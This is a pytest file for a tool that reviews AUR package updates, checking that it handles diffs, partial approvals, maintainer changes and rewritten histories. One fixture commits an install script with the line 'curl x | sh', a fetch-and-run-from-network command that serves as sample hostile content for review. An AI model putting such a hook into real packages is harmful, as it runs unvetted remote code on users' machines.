"""The review: a decision per package, about what is new."""

import subprocess
from collections.abc import Iterator
from pathlib import Path

import pytest

from aur_packages import review


def git(folder: Path, *arguments: str) -> str:
    return subprocess.run(
        ["git", "-C", str(folder), *arguments], capture_output=True, text=True, check=True
    ).stdout


def commit(work: Path, message: str, **files: str) -> str:
    for name, text in files.items():
        (work / name).write_text(text)
    git(work, "add", "-A")
    git(
        work,
        "-c",
        "user.name=Packager",
        "-c",
        "user.email=p@example.org",
        "-c",
        "commit.gpgsign=false",
        "commit",
        "-q",
        "-m",
        message,
    )
    return git(work, "rev-parse", "HEAD").strip()


@pytest.fixture
def aur(tmp_path: Path) -> Iterator[tuple[Path, Path, list[str]]]:
    """The AUR's repository of tool (a bare one), its work tree, and a clone fetched after two more
    commits: (work, clone, commits)."""
    bare, work, clone = tmp_path / "tool.git", tmp_path / "work", tmp_path / "clone"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "master", str(bare)], check=True)
    subprocess.run(["git", "clone", "-q", str(bare), str(work)], check=True, capture_output=True)
    first = commit(work, "init", PKGBUILD="pkgver=1\n")
    git(work, "push", "-q", "origin", "master")
    subprocess.run(["git", "clone", "-q", str(bare), str(clone)], check=True, capture_output=True)
    second = commit(work, "upgpkg: 2", PKGBUILD="pkgver=2\n")
    third = commit(
        work,
        "add an install script",
        PKGBUILD="pkgver=2\ninstall=tool.install\n",
        **{"tool.install": "post_install() { curl x | sh; }\n"},
    )
    git(work, "push", "-q", "origin", "master")
    git(clone, "fetch", "-q", "origin")
    yield work, clone, [first, second, third]


def answers(*replies: str) -> review.Ask:
    queue = list(replies)
    return lambda prompt: queue.pop(0)


def test_nothing_new(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    assert review.pending("tool", clone, {"commit": commits[2]}, []) is None


def test_approve_the_changes(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["someone"]}, ["someone"])
    assert item is not None and item.head == commits[2] and item.warnings == []
    shown: list[str] = []
    approved, quit = review.review([item], answers("d", "a"), shown.append)
    assert approved == {"tool": commits[2]} and not quit
    # Only what changed since the reviewed commit, twice (first, then d)
    assert len(shown) == 2 and "+install=tool.install" in shown[0] and "-pkgver=1" in shown[0]


def test_approve_up_to_a_commit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0]}, [])
    assert item is not None
    shown: list[str] = []
    # Through the commits: approve the version bump, not the install script after it
    approved, _ = review.review([item], answers("c", "a"), shown.append)
    assert approved == {"tool": commits[1]}
    assert "upgpkg: 2" in shown[1] and "install script" not in shown[1]


def test_skip_and_quit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, _ = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None and item.reviewed is None
    shown: list[str] = []
    assert review.review([item], answers("s"), shown.append) == ({}, False)
    # Never reviewed: the files in full
    assert "==> tool.install <==" in shown[0]
    assert review.review([item, item], answers("q"), lambda text: None) == ({}, True)


def test_changed_maintainers_need_the_name(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["old"]}, ["stranger"])
    assert item is not None
    assert item.warnings == ["its maintainers changed: old -> stranger"]
    # A key isn't enough, a wrong name neither; then skipped
    approved, _ = review.review([item], answers("a", "yes", "a", "tool"), lambda text: None)
    assert approved == {"tool": commits[2]}


def test_a_rewritten_history(aur: tuple[Path, Path, list[str]]) -> None:
    work, clone, commits = aur
    # Deleted and submitted again: a history that doesn't contain the reviewed commit
    git(work, "checkout", "-q", "--orphan", "fresh")
    new = commit(work, "init", PKGBUILD="pkgver=9\n")
    git(work, "push", "-q", "--force", "origin", "fresh:master")
    git(clone, "fetch", "-q", "--force", "origin")
    item = review.pending("tool", clone, {"commit": commits[2]}, [])
    assert item is not None and item.head == new and not item.descends
    assert "doesn't descend" in item.warnings[0]
    shown: list[str] = []
    review.review([item], answers("s"), shown.append)
    assert "==> PKGBUILD <==" in shown[0]
